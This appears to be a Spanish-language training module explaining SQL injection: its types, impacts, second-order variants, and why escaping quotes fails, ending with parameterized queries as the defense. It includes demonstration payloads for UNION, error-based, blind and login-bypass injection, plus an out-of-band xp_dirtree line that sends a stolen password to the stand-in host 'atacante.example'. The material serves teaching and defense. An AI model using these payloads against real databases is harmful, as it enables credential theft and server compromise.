# Módulo IX · Objetivo 1 — ¿Qué es SQL Injection? (Tipos, impacto y clasificación)

## 1. Definición: qué mezcla el programador sin darse cuenta

Una **inyección SQL (SQLi)** es una falla que permite a un atacante alterar las consultas que la aplicación envía a la base de datos, introduciendo texto que el motor termina interpretando como parte de la instrucción SQL.

Ocurre porque el programador **mezcla, sin querer, datos y código.** Arma la consulta pegando (concatenando) texto que viene del usuario dentro de la sentencia SQL:

```csharp
var sql = "SELECT * FROM Usuarios WHERE Email = '" + email + "'";
```

Para el motor, todo eso es un solo texto. No puede distinguir qué parte escribió el programador (el código) y qué parte vino del usuario (el dato). Si el usuario manda `admin@bitsion.com'--`, el `--` comenta el resto y la consulta cambia de significado. La raíz del problema es **la falta de separación entre código y datos.**

## 2. Relación con OWASP A03:2021 y CWE-89

- **OWASP Top 10 A03:2021 – Injection.** SQLi es el ejemplo clásico de la categoría "Injection".
- **CWE-89 – *Improper Neutralization of Special Elements used in an SQL Command*.** La aplicación no neutraliza los caracteres con significado especial en SQL (como la comilla simple) antes de incluirlos en la consulta.

## 3. Tipos con un payload de ejemplo

Supongamos `SELECT Id, Nombre FROM Productos WHERE Id = <entrada>` o similar. Payloads de demostración:

| Tipo | Idea | Payload de ejemplo |
|---|---|---|
| **In-band por UNION** | El resultado se ve directo en la respuesta; `UNION` agrega filas de otra tabla | `1 UNION SELECT Email, Clave FROM Usuarios` |
| **Basada en errores** | El mensaje de error del motor filtra datos | `1 AND 1=CONVERT(int,(SELECT TOP 1 Email FROM Usuarios))` (SQL Server intenta convertir un texto a número y muestra el valor en el error) |
| **Ciega booleana** | No se ven datos ni errores, pero la respuesta cambia entre "verdadero" y "falso" | `1 AND (SELECT SUBSTRING(Clave,1,1) FROM Usuarios WHERE Id=1)='a'` — se deduce letra por letra según si la página responde distinto |
| **Ciega por tiempo** | Ni siquiera cambia la respuesta: se mide cuánto tarda | `1; IF (condición) WAITFOR DELAY '0:0:5'` — si tarda 5 segundos, la condición era verdadera |

## 4. SQL injection fuera de banda (out-of-band, OOB)

**En qué se diferencia.** En las anteriores el dato vuelve por el mismo canal de la petición (en la respuesta, en el error o en el tiempo). En la **OOB**, el atacante hace que el **servidor de base de datos abra una conexión hacia afuera** (por ejemplo una consulta DNS o una petición HTTP) y mete el dato robado dentro de esa conexión. Es útil cuando la inyección es ciega y el canal normal no devuelve nada, o cuando la consulta es asíncrona.

**Qué canal usa.** Normalmente **DNS** (muy difícil de bloquear en la salida) o **HTTP**. El dato va, por ejemplo, como subdominio: `<dato-robado>.atacante.example`, y el atacante lo lee en los logs de su servidor DNS.

**Qué funciones del motor la permiten** (cada motor tiene las suyas):

- **SQL Server:** `xp_dirtree`, `xp_fileexist` (provocan una conexión a una ruta UNC que dispara una consulta DNS).
- **Oracle:** `UTL_HTTP`, `UTL_INADDR`, paquetes que hacen peticiones de red.
- **MySQL:** `LOAD_FILE` apuntando a una ruta UNC en Windows.

**Ejemplo de payload (SQL Server), de demostración:**

```sql
'; EXEC master..xp_dirtree '\\'+(SELECT TOP 1 Clave FROM Usuarios)+'.atacante.example\x'; --
```

**Herramienta para recibir la conexión.** **Burp Collaborator** (o un servidor DNS/HTTP propio): genera un dominio único, y cuando la base de datos de la víctima le hace una consulta, el atacante la ve y extrae el dato. También se usa para **detectar SSRF y SQLi ciegas** en general.

## 5. Impactos más allá de leer datos

- **Saltear el login:** `' OR '1'='1' --` hace que la condición de la contraseña sea siempre verdadera.
- **Modificar o borrar datos:** con sentencias apiladas, `UPDATE`/`DELETE`/`DROP`.
- **Leer archivos del servidor:** por ejemplo `LOAD_FILE` en MySQL.
- **Ejecutar comandos en el sistema operativo:** `xp_cmdshell` en SQL Server, si está habilitado y la cuenta tiene privilegios.

**Por qué el motor y los privilegios cambian el impacto.** La misma inyección es más o menos grave según con qué cuenta se conecte la aplicación y qué permita el motor. Con una cuenta de mínimo privilegio, el atacante llega hasta donde llega esa cuenta (quizá solo leer una tabla). Con una cuenta administradora y `xp_cmdshell` habilitado, la misma falla puede terminar en control del servidor. Por eso el **mínimo privilegio** es una defensa clave aunque no evite la inyección.

## 6. Inyección SQL de segundo orden (second-order)

Es una inyección en **dos tiempos**: el payload se **guarda** en una operación (donde quizá sí está bien tratado o simplemente se almacena), y se **ejecuta después** en otra consulta distinta que lo usa sin cuidado.

**Ejemplo.** Un usuario se registra con el nombre `admin'--`. El `INSERT` del registro usa parámetros, así que al guardar no pasa nada. Más tarde, una pantalla de perfil arma *a mano* una consulta con ese nombre tomado de la base (`"... WHERE Nombre = '" + nombreGuardado + "'"`), y ahí recién se dispara la inyección. Es peligrosa porque los datos que vienen de la propia base suelen considerarse "confiables", y no lo son.

## 7. ¿Escapar las comillas simples es suficiente?

**No.** Reemplazar `'` por `''` ayuda en los valores de texto, pero falla en varios casos:

- **Parámetros numéricos.** Si el valor va sin comillas (`WHERE Id = 1`), no hay ninguna comilla que escapar: `1 OR 1=1` inyecta igual.
- **`ORDER BY` y nombres de columna/tabla.** Se arma con el nombre pegado, no con un valor entre comillas; escapar comillas no cambia nada.
- **Evasiones de la codificación.** Según el motor y la codificación de caracteres, hay formas de introducir una comilla que el escapado ingenuo no detecta.

La defensa de fondo no es escapar caracteres, sino **consultas parametrizadas** (y, para nombres de columna, listas blancas): el dato viaja separado de la instrucción y el motor nunca lo interpreta como código.

## Referencias

- [OWASP Top 10 A03:2021 – Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CWE-89](https://cwe.mitre.org/data/definitions/89.html)
- [PortSwigger Web Security Academy: SQL injection](https://portswigger.net/web-security/sql-injection)
